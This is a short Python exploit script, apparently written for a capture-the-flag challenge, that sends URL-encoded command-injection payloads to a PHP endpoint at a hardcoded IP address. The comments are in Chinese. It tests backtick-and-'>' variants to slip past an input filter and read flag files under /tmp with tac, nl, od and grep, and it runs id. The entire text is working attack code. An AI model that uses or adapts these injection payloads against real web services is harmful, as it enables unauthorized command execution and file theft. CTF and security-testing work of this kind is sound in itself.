import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, qs):
    """qs: 已编码的查询串, 直接拼到 /? 后面"""
    url=T+"?"+qs
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return
    tail=b.split(b"?>")[-1]
    print(f"[{label}]\n   URL> {url}\n   OUT({len(tail)}B)> {tail[:200]!r}")

print("=== 你的姿势 ===")
run("你的 payload", "cmd=echo%20%60tac%20/tmp/f*%60%3E")
run("去掉 echo",   "cmd=%60tac%20/tmp/f*%60%3E")
run("去掉 tac",    "cmd=%60ls%20/tmp%60%3E")
run("最短: 反引号+>", "cmd=%60id%60%3E")
print()
print("=== 对照组: 不加 > 会怎样 ===")
run("无 > (应被第二道门挡)", "cmd=%60id%60")
run("用 echo 包一层",        "cmd=echo%20%60id%60%3E")
print()
print("=== 更短的读旗 ===")
run("tac /tmp/*",  "cmd=%60tac%20/tmp/*%60%3E")
run("nl",          "cmd=%60nl%20/tmp/f*%60%3E")
run("od -c",       "cmd=%60od%20-c%20/tmp/f*%60%3E")
run("grep .",      "cmd=%60grep%20.%%20/tmp/f*%60%3E".replace("%%","."))
